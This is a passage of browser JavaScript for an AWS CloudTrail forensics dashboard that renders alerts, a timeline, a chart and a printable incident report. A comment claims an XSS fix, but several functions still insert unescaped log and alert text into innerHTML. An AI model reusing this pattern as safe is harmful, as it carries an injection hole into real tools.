            const hasErrCode = l.errorCode === "AccessDenied" || l.errorCode === "UnauthorizedOperation";
            const hasLoginFail = l.eventName === "ConsoleLogin" &&
                l.responseElements && l.responseElements.ConsoleLogin === "Failure";
            return hasErrCode || hasLoginFail;
        }).length,
        root: logs.filter(l => l.userIdentity && l.userIdentity.type === "Root").length
    };

    const pillLabels = {
        all: "All Events",
        iam: "IAM Roles",
        s3: "S3 Buckets",
        failures: "Auth Blocks",
        root: "Root Admin"
    };

    document.querySelectorAll(".filter-pill").forEach(pill => {
        const key = pill.dataset.filter;
        const cnt = counts[key] || 0;
        pill.textContent = `${pillLabels[key]} (${cnt})`;
    });
}

// Render right column security alerts
function drawThreatsReport(alertsList) {
    const alertsBox = document.getElementById("findings");
    alertsBox.innerHTML = "";

    if (alertsList.length === 0) {
        alertsBox.innerHTML = `
            <div style="text-align: center; color: var(--text-secondary); padding: 40px 0;">
                <i data-lucide="shield-check" size="28" style="color: var(--success); margin-bottom: 8px; display: block; margin-left: auto; margin-right: auto;"></i>
                All checks passed. No policies violated.
            </div>
        `;
        return;
    }

    alertsList.forEach(alert => {
        const item = document.createElement("div");
        item.className = `alert-item severity-${alert.severity}`;
        item.innerHTML = `
            <div class="alert-item-header">
                <span class="alert-item-title">${alert.title}</span>
                <span class="status-badge ${alert.severity === 'Critical' || alert.severity === 'High' ? 'status-badge-danger' : 'status-badge-warning'}">${alert.severity}</span>
            </div>
            <span class="rule-explain-tag">${alert.category}</span>
            <p class="alert-item-desc">${alert.description}</p>
            <div class="alert-item-action">
                <b>Remediation Plan:</b> ${alert.mitigation}
            </div>
        `;
        alertsBox.appendChild(item);
    });
}

// Draw timeline steps
function drawTimelineFeed(logsList) {
    const feedContainer = document.getElementById("timelineContainer");
    feedContainer.innerHTML = "";

    if (logsList.length === 0) {
        feedContainer.innerHTML = `<div style="text-align: center; color: var(--text-secondary); padding: 40px 0;">No active timeline logs loaded.</div>`;
        return;
    }

    logsList.forEach(log => {
        const eventNode = document.createElement("div");
        
        const hasFailed = log.errorCode === "AccessDenied" || log.errorCode === "UnauthorizedOperation";
        const isCritical = criticalApisList.includes(log.eventName);
        
        let indicator = "Low";
        if (hasFailed && isCritical) indicator = "Critical";
        else if (isCritical) indicator = "High";
        else if (hasFailed) indicator = "Medium";

        eventNode.className = `timeline-node ${indicator}`;
        // BUG FIX: Use data-eventid attribute instead of inline onclick with eventTime string,
        // which prevents XSS/injection and correctly handles duplicate timestamps.
        const panel = document.createElement("div");
        panel.className = "timeline-panel";
        panel.dataset.eventid = log.eventID || "";
        panel.dataset.eventtime = log.eventTime || "";
        panel.innerHTML = `
            <div class="timeline-stamp">${formatDateString(log.eventTime)}</div>
            <div class="timeline-info">
                <span>${log.eventName}</span>
                <span style="font-size: 11px; font-weight: normal; color: var(--text-secondary);">by ${getIdentityName(log)}</span>
            </div>
        `;
        panel.addEventListener("click", () => openDetailsFromTimeline(log.eventID, log.eventTime));
        const dot = document.createElement("div");
        dot.className = "timeline-dot";
        eventNode.appendChild(dot);
        eventNode.appendChild(panel);
        feedContainer.appendChild(eventNode);
    });
}

// BUG FIX: Match by eventID first (unique), fall back to eventTime for logs without an ID
window.openDetailsFromTimeline = function(eventId, eventTime) {
    const matchedLog = eventId
        ? logsData.find(l => l.eventID === eventId)
        : logsData.find(l => l.eventTime === eventTime);
    if (matchedLog) showEventDetails(matchedLog);
}

// â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•
// drawPrintReportLayout   —   Generates ONE compact, professional
// report injected into #printReport. No scatter, no gaps.
// â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•â•
function drawPrintReportLayout(alertsList, finalScore) {

    // â”€â”€ 1. Build screen remediation cards (dashboard view) â”€â”€
    const screenRecs = document.getElementById("reportRecommendations");
    screenRecs.innerHTML = "";
    if (alertsList.length === 0) {
        screenRecs.innerHTML = `<div style="color:var(--success); font-weight:500; display:flex; align-items:center; gap:6px; font-size:13px;">
            <i data-lucide="check-circle-2"></i>&nbsp; System patterns normal. All security policy checks passed.</div>`;
    } else {
        alertsList.forEach((alert, i) => {
            const card = document.createElement("div");
            card.className = "alert-item";
            card.style.borderLeftColor = "var(--success)";
            card.innerHTML = `
                <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:4px; flex-wrap:wrap; gap:6px;">
                    <strong style="color:var(--text-primary); font-size:13px;">Action #${i + 1}: ${alert.category}</strong>
                    <span class="status-badge status-badge-info">${alert.severity} Priority</span>
                </div>
                <p style="color:var(--text-secondary); margin-bottom:6px; font-size:11px;">${alert.description}</p>
                <div style="color:var(--success); background-color:var(--success-bg); padding:6px 10px; border-radius:4px; font-size:11px;">
                    <b>Remediation:</b> ${alert.mitigation}
                </div>`;
            screenRecs.appendChild(card);
        });
    }
    lucide.createIcons();

    // â”€â”€ 2. Compute stats â”€â”€
    const now         = new Date();
    const dateStr     = now.toLocaleString("en-GB", { day:"2-digit", month:"short", year:"numeric", hour:"2-digit", minute:"2-digit" });
    const totalEvents = logsData.length;
    const totalUsers  = new Set(logsData.map(l => getIdentityName(l))).size;
    const highRisk    = logsData.filter(l => criticalApisList.includes(l.eventName)).length;
    const authFails   = logsData.filter(l => {
        const errCode = l.errorCode === "AccessDenied" || l.errorCode === "UnauthorizedOperation";
        const loginFail = l.eventName === "ConsoleLogin" && l.responseElements && l.responseElements.ConsoleLogin === "Failure";
        return errCode || loginFail;
    }).length;
    const uniqueIPs   = new Set(logsData.map(l => l.sourceIPAddress).filter(Boolean)).size;
    const fileName    = pendingFileName || "Unknown";
    const isClean     = alertsList.length === 0;

    // â”€â”€ 3. Helper: compact section heading â”€â”€
    const sec = (n, title) =>
        `<div style="font-size:9.5px;font-weight:700;color:#fff;background:#1e293b;padding:4px 8px;margin:10px 0 6px;letter-spacing:.05em;text-transform:uppercase;">
            ${n}. ${title}
        </div>`;

    // â”€â”€ 4. Helper: rpt table â”€â”€
    const tblHead = (cols) => {
        const ths = cols.map(c => `<th style="padding:4px 6px;border:1px solid #334155;background:#1e293b;color:#fff;font-size:8px;font-weight:700;text-transform:uppercase;letter-spacing:.03em;word-break:break-word;">${c}</th>`).join("");
        return `<table style="width:100%;border-collapse:collapse;margin:0 0 8px;font-size:8.5px;table-layout:fixed;"><thead><tr>${ths}</tr></thead><tbody>`;
    };
    const tblEnd = `</tbody></table>`;
    const tdBase = `style="padding:3px 6px;border:1px solid #e2e8f0;word-break:break-word;overflow-wrap:break-word;vertical-align:top;line-height:1.4;color:#374151;"`;

    // â”€â”€ 5. Service breakdown â”€â”€
    const svcCounts = {};
    logsData.forEach(l => { const s = l.eventSource || "unknown"; svcCounts[s] = (svcCounts[s]||0)+1; });
    let svcRows = "";
    Object.entries(svcCounts).sort((a,b)=>b[1]-a[1]).forEach(([svc, cnt]) => {
        const pct  = totalEvents > 0 ? ((cnt/totalEvents)*100).toFixed(1) : "0";
        const high = ["iam.amazonaws.com","signin.amazonaws.com"].includes(svc);
        const bg   = high ? "#fef2f2" : "transparent";
        svcRows += `<tr style="background:${bg};">
            <td ${tdBase}><code style="font-size:8px;color:#1d4ed8;">${svc}</code></td>
            <td ${tdBase} style="text-align:center;font-weight:700;">${cnt}</td>
            <td ${tdBase} style="text-align:center;">${pct}%</td>
            <td ${tdBase} style="font-weight:700;color:${high?"#dc2626":"#059669"};">${high?"\u26A0 Elevated":"\u2713 Normal"}</td>
        </tr>`;
    });
    const svcTable = tblHead(["AWS Service Endpoint","Events","% Total","Risk"]) + svcRows + tblEnd;

    // â”€â”€ 6. IP analysis â”€â”€
    const ipMap = {};
    logsData.forEach(l => {
        const ip = l.sourceIPAddress || "unknown";
        const denied = l.errorCode === "AccessDenied" || l.errorCode === "UnauthorizedOperation";
        if (!ipMap[ip]) ipMap[ip] = { total:0, denied:0, events:new Set() };
        ipMap[ip].total++;
        if (denied) ipMap[ip].denied++;
        ipMap[ip].events.add(l.eventName);
    });
    let ipRows = "";
    Object.entries(ipMap).sort((a,b)=>b[1].total-a[1].total).forEach(([ip, d]) => {
        const risk = d.denied >= 3 ? `<span style="color:#dc2626;font-weight:700;">HIGH</span>`
                   : d.denied > 0  ? `<span style="color:#d97706;font-weight:700;">SUSPICIOUS</span>`
                   :                 `<span style="color:#059669;font-weight:700;">Normal</span>`;
        const bg = d.denied >= 3 ? "#fef2f2" : d.denied > 0 ? "#fffbeb" : "transparent";
        ipRows += `<tr style="background:${bg};">
            <td ${tdBase}><strong style="font-family:monospace;font-size:8px;">${ip}</strong></td>
            <td ${tdBase} style="text-align:center;">${d.total}</td>
            <td ${tdBase} style="text-align:center;color:${d.denied>0?"#dc2626":"#111827"};font-weight:${d.denied>0?"700":"400"};">${d.denied}</td>
            <td ${tdBase} style="font-size:7.5px;">${Array.from(d.events).join(", ")}</td>
            <td ${tdBase}>${risk}</td>
        </tr>`;
    });
    const ipTable = tblHead(["Source IP","Events","Auth Fails","APIs Called","Assessment"]) + ipRows + tblEnd;

    // â”€â”€ 7. IAM identity profile â”€â”€
    const iamMap = {};
    logsData.forEach(l => {
        const name = getIdentityName(l);
        const type = l.userIdentity ? (l.userIdentity.type || "  —  ") : "  —  ";
        const denied   = l.errorCode === "AccessDenied" || l.errorCode === "UnauthorizedOperation";
        const critical = criticalApisList.includes(l.eventName);
        if (!iamMap[name]) iamMap[name] = { type, total:0, critical:0, denied:0 };
        iamMap[name].total++;
        if (denied)   iamMap[name].denied++;
        if (critical) iamMap[name].critical++;
    });
    let iamRows = "";
    Object.entries(iamMap).sort((a,b)=>b[1].critical-a[1].critical).forEach(([name, d]) => {
        const risk = d.type === "Root"            ? `<span style="color:#dc2626;font-weight:700;">CRITICAL</span>`
                   : d.critical>0 && d.denied>0   ? `<span style="color:#dc2626;font-weight:700;">HIGH</span>`
                   : d.critical>0 || d.denied>0   ? `<span style="color:#d97706;font-weight:700;">MEDIUM</span>`
                   :                                `<span style="color:#059669;font-weight:700;">Low</span>`;
        const bg = d.type==="Root" ? "#fef2f2" : d.critical>0 ? "#fffbeb" : "transparent";
        iamRows += `<tr style="background:${bg};">
            <td ${tdBase}><strong>${name}</strong></td>
            <td ${tdBase} style="font-family:monospace;font-size:7.5px;color:#6b7280;">${d.type}</td>
            <td ${tdBase} style="text-align:center;">${d.total}</td>
            <td ${tdBase} style="text-align:center;color:${d.critical>0?"#dc2626":"#111827"};font-weight:${d.critical>0?"700":"400"};">${d.critical}</td>
            <td ${tdBase} style="text-align:center;color:${d.denied>0?"#dc2626":"#111827"};font-weight:${d.denied>0?"700":"400"};">${d.denied}</td>
            <td ${tdBase}>${risk}</td>
        </tr>`;
    });
    const iamTable = tblHead(["Identity","Type","API Calls","Critical","Auth Fails","Risk"]) + iamRows + tblEnd;

    // â”€â”€ 8. Findings â”€â”€
    let findingsHtml = "";
    if (isClean) {
        findingsHtml = `<div style="background:#ecfdf5;border:1px solid #6ee7b7;border-radius:4px;padding:7px 10px;font-size:9px;color:#065f46;font-weight:600;">
            \u2713 No threat findings detected. All ${totalEvents} events passed all security policy checks.</div>`;
    } else {
        alertsList.forEach((alert, idx) => {
            const sColor = (alert.severity === "Critical" || alert.severity === "High") ? "#dc2626" : "#d97706";
            const sBg    = (alert.severity === "Critical" || alert.severity === "High") ? "#fef2f2" : "#fffbeb";
            findingsHtml += `
            <div style="border-left:3px solid ${sColor};background:${sBg};padding:6px 10px;margin-bottom:6px;border-radius:0 3px 3px 0;page-break-inside:avoid;">
                <div style="display:flex;align-items:flex-start;gap:6px;flex-wrap:wrap;margin-bottom:3px;">
                    <span style="font-size:9.5px;font-weight:700;color:#111827;flex:1;min-width:0;">F${idx+1}: ${alert.title}</span>
                    <span style="font-size:8px;font-weight:700;color:${sColor};border:1px solid ${sColor};padding:1px 5px;border-radius:3px;white-space:nowrap;flex-shrink:0;">${alert.severity.toUpperCase()}</span>
                </div>
                <div style="font-size:7.5px;color:#9ca3af;text-transform:uppercase;font-weight:600;margin-bottom:3px;">Category: ${alert.category}</div>
                <p style="font-size:8.5px;color:#374151;margin:0 0 4px;line-height:1.5;">${alert.description}</p>
                <div style="font-family:monospace;font-size:7.5px;background:#fff;border:1px solid #e5e7eb;border-radius:2px;padding:4px 6px;margin-bottom:4px;color:#374151;white-space:pre-wrap;word-break:break-all;overflow-wrap:break-word;line-height:1.6;">${alert.details}</div>
                <div style="font-size:8px;background:#f0fdf4;border:1px solid #86efac;padding:4px 7px;border-radius:3px;color:#166534;overflow-wrap:break-word;"><strong>Remediation:</strong> ${alert.mitigation}</div>
            </div>`;
        });
    }

    // â”€â”€ 9. Remediation checklist â”€â”€
    let mitigHtml = "";
    if (isClean) {
        mitigHtml = `<div style="background:#ecfdf5;border:1px solid #6ee7b7;border-radius:4px;padding:7px 10px;font-size:9px;color:#065f46;font-weight:600;">
            \u2713 No remediation required. All checks passed.</div>`;
    } else {
        alertsList.forEach((alert, i) => {
            mitigHtml += `
            <div style="display:flex;gap:6px;align-items:flex-start;border:1px solid #e5e7eb;padding:5px 8px;margin-bottom:5px;border-radius:3px;page-break-inside:avoid;background:#fafafa;">
                <span style="font-size:8.5px;font-weight:800;color:#6b7280;flex-shrink:0;margin-top:1px;">[${i+1}]</span>
                <div style="flex:1;min-width:0;">
                    <div style="font-size:8.5px;font-weight:700;color:#111827;margin-bottom:2px;">${alert.title} <span style="color:#6b7280;font-weight:500;">  —   ${alert.severity}</span></div>
                    <div style="font-size:8px;color:#059669;background:#f0fdf4;border:1px solid #86efac;padding:3px 6px;border-radius:2px;overflow-wrap:break-word;">
                        â˜ <strong>Action:</strong> ${alert.mitigation}
                    </div>
                </div>
            </div>`;
        });
    }

    // â”€â”€ 10. Event log table â”€â”€
    let evRows = "";
    logsData.forEach((log, i) => {
        const failed   = log.errorCode === "AccessDenied" || log.errorCode === "UnauthorizedOperation"
                      || (log.eventName === "ConsoleLogin" && log.responseElements && log.responseElements.ConsoleLogin === "Failure");
        const critical = criticalApisList.includes(log.eventName);
        const bg       = failed ? "#fef2f2" : critical ? "#fffbeb" : (i%2===0 ? "#fff" : "#f9fafb");
        const statTxt  = failed ? "DENIED" : "OK";
        const statClr  = failed ? "#dc2626" : "#059669";
        const ts       = (log.eventTime|| "--").replace("T"," ").replace("Z","").substring(0,19);
        const svc      = (log.eventSource|| "--").replace(".amazonaws.com","");
        evRows += `<tr style="background:${bg};">
            <td ${tdBase} style="text-align:center;color:#6b7280;font-weight:600;font-size:8px;">${i+1}</td>
            <td ${tdBase} style="font-family:monospace;font-size:7.5px;">${ts}</td>
            <td ${tdBase} style="font-size:8px;"><strong>${getIdentityName(log)}</strong></td>
            <td ${tdBase} style="font-size:7.5px;color:#1d4ed8;font-family:monospace;font-weight:600;">${log.eventName}</td>
            <td ${tdBase} style="font-size:7.5px;color:#4b5563;">${svc}</td>
            <td ${tdBase} style="font-family:monospace;font-size:7.5px;">${log.awsRegion||"  —  "}</td>
            <td ${tdBase} style="font-family:monospace;font-size:7.5px;">${log.sourceIPAddress||"  —  "}</td>
            <td ${tdBase} style="font-weight:700;color:${statClr};font-size:8px;">${statTxt}</td>
        </tr>`;
    });
    const evTable = tblHead(["#","Timestamp","Identity","API Event","Service","Region","Source IP","Status"]) + evRows + tblEnd;

    // â”€â”€ 11. Assemble the full report as one compact HTML string â”€â”€
    const verdictBg  = isClean ? "#ecfdf5" : "#fef2f2";
    const verdictBdr = isClean ? "#6ee7b7" : "#fca5a5";
    const verdictClr = isClean ? "#065f46" : "#991b1b";
    const verdictTxt = isClean
        ? `<strong>\u2713 VERDICT: CLEAN</strong>   —   No threat signatures detected. All ${totalEvents} events passed security checks.`
        : `<strong>\u26A0 VERDICT: THREATS DETECTED</strong>   —   ${alertsList.length} finding(s) identified. Risk score: <strong>${finalScore} / 100</strong>. Immediate review recommended.`;

    const scoreClr = finalScore >= 75 ? "#dc2626" : finalScore >= 40 ? "#d97706" : "#059669";

    const reportHtml = `
    <div style="font-family:Arial,sans-serif;font-size:9px;color:#111827;width:100%;box-sizing:border-box;line-height:1.4;">

        <!-- COVER HEADER -->
        <div style="display:flex;justify-content:space-between;align-items:flex-start;border-bottom:2px solid #1e293b;padding-bottom:10px;margin-bottom:10px;gap:12px;flex-wrap:wrap;">
            <div style="flex:1;min-width:0;">
                <div style="font-size:8px;font-weight:700;color:#6b7280;text-transform:uppercase;letter-spacing:.07em;margin-bottom:3px;">\uD83D\uDDE1 CloudTrail Investigator   —   AWS Forensics Console</div>
                <div style="font-size:18px;font-weight:800;color:#111827;line-height:1.1;margin-bottom:3px;">AWS CloudTrail Forensics Report</div>
                <div style="font-size:8px;color:#6b7280;">Incident Investigation &amp; Security Audit</div>
            </div>
            <div style="background:#f8fafc;border:1px solid #e2e8f0;border-radius:4px;padding:7px 10px;font-size:8px;min-width:190px;flex-shrink:0;">
                <div style="display:flex;justify-content:space-between;gap:8px;padding:2px 0;border-bottom:1px solid #f1f5f9;"><span style="color:#9ca3af;">Date</span><strong>${dateStr}</strong></div>
                <div style="display:flex;justify-content:space-between;gap:8px;padding:2px 0;border-bottom:1px solid #f1f5f9;"><span style="color:#9ca3af;">Source File</span><strong style="word-break:break-all;">${fileName}</strong></div>
                <div style="display:flex;justify-content:space-between;gap:8px;padding:2px 0;border-bottom:1px solid #f1f5f9;"><span style="color:#9ca3af;">Classification</span><strong style="color:#dc2626;">CONFIDENTIAL</strong></div>
                <div style="display:flex;justify-content:space-between;gap:8px;padding:2px 0;"><span style="color:#9ca3af;">Prepared By</span><strong>Devesh Jain</strong></div>
            </div>
        </div>

        <!-- KPI STRIP -->
        <div style="display:grid;grid-template-columns:repeat(6,1fr);gap:5px;margin-bottom:8px;">
            ${[
                ["Total Events",   totalEvents, "#1d4ed8"],
                ["Unique IAM",     totalUsers,  "#7c3aed"],
                ["Risk Score",     finalScore+" / 100", scoreClr],
                ["Critical APIs",  highRisk,    "#dc2626"],
                ["Auth Failures",  authFails,   "#d97706"],
                ["Source IPs",     uniqueIPs,   "#0891b2"]
            ].map(([lbl, val, clr]) => `
            <div style="border:1px solid #e2e8f0;border-radius:4px;padding:6px 4px;background:#f8fafc;text-align:center;">
                <div style="font-size:7px;color:#6b7280;text-transform:uppercase;font-weight:700;letter-spacing:.03em;margin-bottom:3px;line-height:1.3;">${lbl}</div>
                <div style="font-size:16px;font-weight:800;color:${clr};line-height:1;">${val}</div>
            </div>`).join("")}
        </div>

        <!-- VERDICT BANNER -->
        <div style="background:${verdictBg};border:1px solid ${verdictBdr};border-radius:4px;padding:5px 8px;font-size:8.5px;color:${verdictClr};margin-bottom:10px;overflow-wrap:break-word;">
            ${verdictTxt}
        </div>

        <!-- SECTION 1: FINDINGS -->
        ${sec(1,"Forensic Threat Findings")}
        ${findingsHtml}

        <!-- SECTION 2: SERVICE DISTRIBUTION -->
        ${sec(2,"AWS Service & Event Source Distribution")}
        ${svcTable}

        <!-- SECTION 3: IP ANALYSIS -->
        ${sec(3,"Threat Origin IP Analysis")}
        ${ipTable}

        <!-- SECTION 4: IAM IDENTITY PROFILE -->
        ${sec(4,"IAM Identity Risk Profile")}
        ${iamTable}

        <!-- SECTION 5: EVENT LOG -->
        ${sec(5,"Complete Chronological Event Log")}
        <p style="font-size:7.5px;color:#9ca3af;margin:0 0 4px;">All ${totalEvents} CloudTrail API events in chronological order.</p>
        ${evTable}

        <!-- SECTION 6: REMEDIATION -->
        ${sec(6,"Security Remediation Action Plan")}
        ${mitigHtml}

        <!-- SECTION 7: ACTIVE THREAT DETECTION RULES -->
        ${sec(7,"Active Threat Detection Rules Configured")}
        ${ (() => {
            const ruleTypeLabel = (r) => {
                if (!r.id.startsWith('custom_')) return 'Built-in Engine';
                if (r.type === 'custom_event_name') return `API = ${r.value}`;
                if (r.type === 'custom_access_denied') return 'Access Denied Trigger';
                if (r.type === 'custom_identity') return `Identity contains: ${r.value}`;
                if (r.type === 'custom_source_ip') return `Source IP = ${r.value}`;
                return r.type;
            };
            const sevClr = (s) => s === 'Critical' ? '#dc2626' : s === 'High' ? '#d97706' : s === 'Medium' ? '#2563eb' : '#059669';
            let ruleRows = activeThreatRules.map((r, i) => `
                <tr style="background:${i%2===0?'#fff':'#f9fafb'}">
                    <td style="padding:3px 6px;border:1px solid #e2e8f0;font-size:8px;font-weight:700;color:#6b7280;text-align:center;">${i+1}</td>
                    <td style="padding:3px 6px;border:1px solid #e2e8f0;font-size:8.5px;font-weight:700;color:#111827;">${r.title}</td>
                    <td style="padding:3px 6px;border:1px solid #e2e8f0;font-size:8px;color:#6b7280;">${r.category}</td>
                    <td style="padding:3px 6px;border:1px solid #e2e8f0;font-size:8px;font-weight:700;color:${sevClr(r.severity)};">${r.severity.toUpperCase()}</td>
                    <td style="padding:3px 6px;border:1px solid #e2e8f0;font-size:8px;font-weight:700;color:#1d4ed8;text-align:center;">+${r.points} pts</td>
                    <td style="padding:3px 6px;border:1px solid #e2e8f0;font-size:7.5px;font-family:monospace;color:#4b5563;">${ruleTypeLabel(r)}</td>
                    <td style="padding:3px 6px;border:1px solid #e2e8f0;font-size:7.5px;color:#374151;">${r.description || '—'}</td>
                </tr>
            `).join('');
            return `<table style="width:100%;border-collapse:collapse;font-size:8.5px;margin:0 0 8px;table-layout:fixed;"><thead><tr>
                <th style="padding:4px 6px;border:1px solid #334155;background:#1e293b;color:#fff;font-size:8px;font-weight:700;text-transform:uppercase;letter-spacing:.03em;width:28px;">#</th>
                <th style="padding:4px 6px;border:1px solid #334155;background:#1e293b;color:#fff;font-size:8px;font-weight:700;text-transform:uppercase;">Rule Title</th>
                <th style="padding:4px 6px;border:1px solid #334155;background:#1e293b;color:#fff;font-size:8px;font-weight:700;text-transform:uppercase;">Category</th>
                <th style="padding:4px 6px;border:1px solid #334155;background:#1e293b;color:#fff;font-size:8px;font-weight:700;text-transform:uppercase;width:55px;">Severity</th>
                <th style="padding:4px 6px;border:1px solid #334155;background:#1e293b;color:#fff;font-size:8px;font-weight:700;text-transform:uppercase;width:48px;">Points</th>
                <th style="padding:4px 6px;border:1px solid #334155;background:#1e293b;color:#fff;font-size:8px;font-weight:700;text-transform:uppercase;">Match Trigger</th>
                <th style="padding:4px 6px;border:1px solid #334155;background:#1e293b;color:#fff;font-size:8px;font-weight:700;text-transform:uppercase;">Description</th>
            </tr></thead><tbody>${ruleRows}</tbody></table>
            <p style="font-size:7.5px;color:#9ca3af;margin:0 0 6px;">Total active rules: ${activeThreatRules.length} &nbsp;|&nbsp; Maximum possible threat score (uncapped): ${activeThreatRules.reduce((s,r)=>s+r.points,0)} pts</p>`;
        })() }

        <!-- SIGN-OFF -->
        <div style="display:grid;grid-template-columns:1fr 1fr 1fr;gap:16px;margin-top:14px;border-top:2px dashed #d1d5db;padding-top:10px;">
            <div>
                <div style="font-size:7.5px;color:#9ca3af;text-transform:uppercase;font-weight:600;letter-spacing:.05em;margin-bottom:4px;">Report Compiled By</div>
                <div style="font-size:11px;font-weight:700;color:#111827;">Devesh Jain</div>
                <div style="font-size:8px;color:#6b7280;">AWS Cloud Forensics Analyst</div>
            </div>
            <div>
                <div style="font-size:7.5px;color:#9ca3af;text-transform:uppercase;font-weight:600;letter-spacing:.05em;margin-bottom:4px;">Security Lead Sign-off</div>
                <div style="border-bottom:1px solid #9ca3af;height:18px;margin-bottom:3px;"></div>
                <div style="font-size:8px;color:#9ca3af;">Signature / Date</div>
            </div>
            <div>
                <div style="font-size:7.5px;color:#9ca3af;text-transform:uppercase;font-weight:600;letter-spacing:.05em;margin-bottom:4px;">Management Authorization</div>
                <div style="border-bottom:1px solid #9ca3af;height:18px;margin-bottom:3px;"></div>
                <div style="font-size:8px;color:#9ca3af;">Signature / Date</div>
            </div>
        </div>

        <!-- FOOTER NOTE -->
        <div style="margin-top:8px;font-size:7px;color:#9ca3af;text-align:center;border-top:1px solid #f1f5f9;padding-top:6px;line-height:1.6;">
            This report was auto-generated by CloudTrail Investigator Console and is classified INTERNAL / CONFIDENTIAL.
            Findings should be treated with appropriate security discretion and retained for audit records.
        </div>

    </div>`;

    // â”€â”€ 12. Inject into the single #printReport container â”€â”€
    const container = document.getElementById("printReport");
    container.innerHTML = reportHtml;
}

// Helper kept for legacy calls (no longer used in main report but kept for safety)
function buildRptTableStart(headers) {
    const ths = headers.map(h => `<th style="padding:4px 6px;border:1px solid #334155;background:#1e293b;color:#fff;font-size:8px;font-weight:700;text-transform:uppercase;">${h}</th>`).join("");
    return `<table style="width:100%;border-collapse:collapse;margin:0 0 8px;font-size:8.5px;table-layout:fixed;"><thead><tr>${ths}</tr></thead><tbody>`;
}
function drawAnalyticsChart(logs) {
    const isDarkTheme = document.body.classList.contains("dark-mode");
    const labelsTextColor = isDarkTheme ? "#94a3b8" : "#475569";
    const gridLinesColor = isDarkTheme ? "#334155" : "#e2e8f0";

    const eventSourceCounts = {};
    logs.forEach(l => {
        // BUG FIX: Guard against null/undefined eventSource (some CloudTrail records omit it)
        const shortName = (l.eventSource || "unknown").split(".")[0];
        eventSourceCounts[shortName] = (eventSourceCounts[shortName] || 0) + 1;
    });

    const categoriesList = Object.keys(eventSourceCounts);
    const categoryCountsList = Object.values(eventSourceCounts);

    // Update in-place to prevent infinite layout recalculation loops
    if (categoryChartInstance) {
        categoryChartInstance.data.labels = categoriesList.map(l => l.toUpperCase());
        categoryChartInstance.data.datasets[0].data = categoryCountsList;
        categoryChartInstance.options.scales.y.grid.color = gridLinesColor;
        categoryChartInstance.options.scales.y.ticks.color = labelsTextColor;
        // Ensure integer-only ticks on update path too
        categoryChartInstance.options.scales.y.ticks.stepSize = 1;
        categoryChartInstance.options.scales.y.ticks.precision = 0;
        categoryChartInstance.options.scales.x.ticks.color = labelsTextColor;
        categoryChartInstance.update();
    } else {
        const ctxElement = document.getElementById("categoryChart").getContext("2d");
        categoryChartInstance = new Chart(ctxElement, {
            type: 'bar',
            data: {
                labels: categoriesList.map(l => l.toUpperCase()),
                datasets: [{
                    label: 'Logs Count',
                    data: categoryCountsList,
                    backgroundColor: [
                        'rgba(59, 130, 246, 0.75)',
                        'rgba(124, 58, 237, 0.75)',
                        'rgba(245, 158, 11, 0.75)',
                        'rgba(16, 185, 129, 0.75)',
                        'rgba(239, 68, 68, 0.75)'
                    ],
                    borderColor: [
                        '#3b82f6',
                        '#7c3aed',
                        '#f59e0b',
                        '#10b981',
                        '#ef4444'
                    ],
                    borderWidth: 1.2,
                    borderRadius: 4
                }]
            },
            options: {
                responsive: true,
                maintainAspectRatio: false,
                plugins: {
                    legend: { display: false }
                },
                scales: {
                    y: {
                        beginAtZero: true,
                        grid: { color: gridLinesColor },
                        ticks: {
                            color: labelsTextColor,
                            font: { family: 'Outfit', size: 11 },
                            // Force integer-only tick marks   —   no 0.5, 1.5 etc.
                            stepSize: 1,
                            precision: 0,
                            callback: function(value) {
                                return Number.isInteger(value) ? value : null;
                            }
                        }
                    },
                    x: {
                        grid: { display: false },
                        ticks: { color: labelsTextColor, font: { family: 'Outfit', size: 11 } }
                    }
                }
            }
        });
    }
}

// Slide panel inspector drawer actions
function showEventDetails(log) {
    document.getElementById("drawerEventSource").innerText = log.eventSource;
    document.getElementById("drawerUserAgent").innerText = log.userAgent || "N/A";
    document.getElementById("drawerErrorCode").innerText = log.errorCode || "None (Success)";
    document.getElementById("drawerErrorMessage").innerText = log.errorMessage || "None";
    
    document.getElementById("drawerRawJson").innerText = JSON.stringify(log, null, 2);
    
    document.getElementById("drawerPanel").classList.add("open");
    document.getElementById("drawerOverlay").classList.add("open");
}

function hideEventDetails() {
    document.getElementById("drawerPanel").classList.remove("open");
    document.getElementById("drawerOverlay").classList.remove("open");
}

// Utilities
function formatDateString(isoString) {
    if (!isoString) return "unknown time";
    const d = new Date(isoString);
    if (isNaN(d.getTime())) return "invalid time";
    return d.toLocaleDateString() + " " + d.toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' });
}

// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
// Inline embedded sample datasets   —   no fetch() / server required.
// Works when opened as file:// or served via HTTP.
// â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€

const SAMPLE_ATTACK_RECORDS = [
